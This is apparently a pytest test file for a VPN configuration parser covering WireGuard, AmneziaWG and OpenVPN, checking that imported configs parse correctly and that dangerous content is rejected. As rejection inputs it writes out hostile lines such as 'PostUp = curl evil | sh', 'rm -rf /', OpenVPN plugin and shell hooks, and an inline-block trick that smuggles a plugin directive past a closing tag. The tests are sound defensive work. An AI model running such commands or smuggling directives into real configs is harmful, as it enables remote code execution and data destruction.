import base64
import os
import sys

import pytest

from lds.core.errors import LdsError
from lds.network.vpn import openvpn, wireguard

KEY = base64.b64encode(os.urandom(32)).decode()
PEER = base64.b64encode(os.urandom(32)).decode()
WG = f"""
[Interface]
PrivateKey = {KEY}
Address = 10.8.0.2/32, fd00::2/128
DNS = 10.8.0.1, corp.example
MTU = 1380

[Peer]
PublicKey = {PEER}
PresharedKey = {KEY}
Endpoint = vpn.example.com:51820
AllowedIPs = 0.0.0.0/0, ::/0
PersistentKeepalive = 25
"""


def test_wireguard_parse_and_render():
    res = wireguard.parse_conf(WG)
    s = res["settings"]
    assert s["addresses"] == ["10.8.0.2/32", "fd00::2/128"] and s["dns"] == ["10.8.0.1"] and s["mtu"] == 1380
    assert s["peers"][0]["persistent_keepalive"] == 25
    assert any("search domains" in w for w in res["warnings"])
    assert len(base64.b64decode(res["public_key"])) == 32
    conf = wireguard.render_wg_setconf(KEY, s["peers"], None)
    assert "Address" not in conf and "DNS" not in conf and f"PublicKey = {PEER}" in conf


@pytest.mark.parametrize("bad", [
    WG.replace("MTU = 1380", "PostUp = curl evil | sh"),
    WG.replace("MTU = 1380", "PreUp = rm -rf /"),
    WG.replace(f"PublicKey = {PEER}", "PublicKey = notbase64!!"),
    WG.replace("Endpoint = vpn.example.com:51820", "Endpoint = vpn.example.com"),
    WG.replace("[Peer]", "[Bogus]"),
])
def test_wireguard_rejects(bad):
    with pytest.raises(LdsError):
        wireguard.parse_conf(bad)


AWG = WG.replace("MTU = 1380", "MTU = 1380\nJc = 4\nJmin = 40\nJmax = 70\nS1 = 52\nS2 = 16\nH1 = 1734119843\n"
                 "H2 = 1256390723\nH3 = 862185472\nH4 = 2069917421")


def test_an_amneziawg_conf_keeps_its_obfuscation_for_awg():
    """tcp_ip-2: an AmneziaWG .conf (Jc, Jmin, Jmax, S1, S2, H1-H4) imports as a WireGuard network with them; awg's
    setconf gets them in [Interface], wg's none."""
    s = wireguard.parse_conf(AWG)["settings"]
    assert s["amnezia"] == {"jc": 4, "jmin": 40, "jmax": 70, "s1": 52, "s2": 16, "h1": 1734119843,
                            "h2": 1256390723, "h3": 862185472, "h4": 2069917421}  # fmt: skip
    conf = wireguard.render_wg_setconf(KEY, s["peers"], None, s["amnezia"])
    head = conf.split("[Peer]")[0]
    assert "Jc = 4\n" in head and "S2 = 16\n" in head and "H4 = 2069917421\n" in head
    # "Jc =": a random base64 key holds "Jc" in about 1 run in 50
    assert "Jc =" not in wireguard.render_wg_setconf(KEY, s["peers"], None) and "amnezia" not in wireguard.parse_conf(WG)[
        "settings"]  # fmt: skip
    from lds.schemas.network import WireGuardSettings

    assert WireGuardSettings.model_validate({**s, "private_key": KEY}).amnezia == s["amnezia"]


@pytest.mark.parametrize("bad", [
    AWG.replace("Jc = 4", "Jc = 400"),  # more junk packets than awg allows
    AWG.replace("S2 = 16", "S2 = 108"),  # S1 + 56: init and response of one size
    AWG.replace("H2 = 1256390723", "H2 = 1734119843"),  # two message types with one header
    AWG.replace("Jmin = 40", "Jmin = 90"),  # Jmin above Jmax
    AWG.replace("Jc = 4", "Jc = 0").replace("Jmin = 40", "Jmin = 90"),  # amneziawg-go refuses it without junk too
    WG.replace("MTU = 1380", "MTU = 1380\nH1 = 2"),  # WireGuard's response type, which H2 keeps
    AWG.replace("Jc = 4", "Jc = four"),
    AWG.replace("Jc = 4", "I1 = <b 0xf6ab>"),  # AmneziaWG 2.0's special junk packets: not 1.0's parameters
])
def test_amneziawg_parameters_are_checked_as_awg_does(bad):
    with pytest.raises(LdsError):
        wireguard.parse_conf(bad)
    with pytest.raises(LdsError):  # the root helper checks what it is given again
        wireguard.check_amnezia({"jc": True})


def test_amneziawg_headers_not_given_keep_wireguards_types():
    assert wireguard.check_amnezia({"h1": 1}) == {"h1": 1}  # WireGuard's own type: nothing collides
    assert wireguard.check_amnezia({"h1": 5, "jc": 0, "jmin": 0}) == {"h1": 5, "jc": 0, "jmin": 0}
    with pytest.raises(LdsError, match="types 1-4"):
        wireguard.check_amnezia({"h3": 4})


@pytest.mark.skipif(sys.platform == "win32", reason="lds-helper and its network namespaces are Linux's")
def test_an_amneziawg_tunnels_status_is_read_with_awg(monkeypatch):
    """tcp_ip-2: stock wg cannot reach an amneziawg interface (its UAPI socket is under /var/run/amneziawg, the
    module has its own genetlink family): an AmneziaWG session's status runs `awg show`, a WireGuard one's `wg show`."""
    from lds.helper import ops

    calls = []
    dump = "priv\tpub\t51820\toff\npeer\t(none)\t198.51.100.7:51820\t0.0.0.0/0\t1700000000\t10\t20\toff\n"
    monkeypatch.setattr(ops, "tool", lambda name: f"/usr/bin/{name}")
    monkeypatch.setattr(ops, "run", lambda *argv, check=True: calls.append(argv) or dump)
    for awg in (True, False):
        st = ops.wireguard_status("lds-ns", "lw0", awg=awg)
        assert st["up"] and st["peers"][0]["endpoint"] == "198.51.100.7:51820"
    assert [c[4] for c in calls] == ["/usr/bin/awg", "/usr/bin/wg"], calls


OVPN = """client
dev tun
proto udp
remote vpn.example.com 1194
remote 203.0.113.5 443 tcp
nobind
persist-key
auth-user-pass
remote-cert-tls server
verb 3
<ca>
-----BEGIN CERTIFICATE-----
MIIB
-----END CERTIFICATE-----
</ca>
<tls-crypt>
-----BEGIN OpenVPN Static key V1-----
abcd
-----END OpenVPN Static key V1-----
</tls-crypt>
"""


def test_openvpn_parse_extracts_inline_and_remotes():
    res = openvpn.parse_ovpn(OVPN)
    assert res["remotes"] == [{"host": "vpn.example.com", "port": 1194, "proto": "udp"},
                              {"host": "203.0.113.5", "port": 443, "proto": "tcp"}]
    assert set(res["inline"]) == {"ca", "tls-crypt"}
    assert "BEGIN" not in res["config"]
    text = openvpn.render(res["config"], res["inline"], auth_file="/run/x/auth")
    assert text.endswith("auth-user-pass /run/x/auth\nscript-security 1\n")
    assert "<tls-crypt>" in text


@pytest.mark.parametrize("line", ["up /tmp/x.sh", "script-security 2", "plugin /lib/evil.so", "config other.ovpn",
                                  "management 0.0.0.0 7505", "ca /etc/ssl/ca.pem", "auth-user-pass creds.txt",
                                  "dev tap0", "log /etc/passwd", "route-up /bin/sh", "setenv PATH /tmp",
                                  "unknown-directive 1", "--up evil"])
def test_openvpn_rejects_dangerous_directives(line):
    with pytest.raises(LdsError):
        openvpn.parse_ovpn(OVPN.replace("verb 3", line))


def test_openvpn_needs_ca_and_remote():
    with pytest.raises(LdsError):
        openvpn.parse_ovpn("client\ndev tun\nremote x 1\n")
    with pytest.raises(LdsError):
        openvpn.parse_ovpn("client\ndev tun\n<ca>\nx\n</ca>\n")


@pytest.mark.parametrize("trick", ["</ca> trailing", "</ca>\tplugin /tmp/x.so", "  </ca>x", "<key>",
                                   "-----END CERTIFICATE-----\n</ca\n"])
def test_openvpn_inline_block_cannot_smuggle_directives(trick):
    # OpenVPN closes an inline block on a line *starting* with </tag> and parses the rest as directives
    cfg = "client\ndev tun\nremote x 1194\n<ca>\n-----BEGIN CERTIFICATE-----\nMIIB\n" + trick + \
          "\nplugin /tmp/evil.so\n</ca>\n"
    with pytest.raises(LdsError):
        openvpn.parse_ovpn(cfg)


def test_openvpn_static_key_comments_are_accepted():
    cfg = "client\ndev tun\nremote x 1194\n<ca>\n-----BEGIN CERTIFICATE-----\nMIIB+/=\n-----END CERTIFICATE-----\n" \
          "</ca>\n<tls-auth>\n#\n# 2048 bit OpenVPN static key\n#\n-----BEGIN OpenVPN Static key V1-----\n" \
          "0a1b2c\n-----END OpenVPN Static key V1-----\n</tls-auth>\nkey-direction 1\n"
    assert set(openvpn.parse_ovpn(cfg)["inline"]) == {"ca", "tls-auth"}
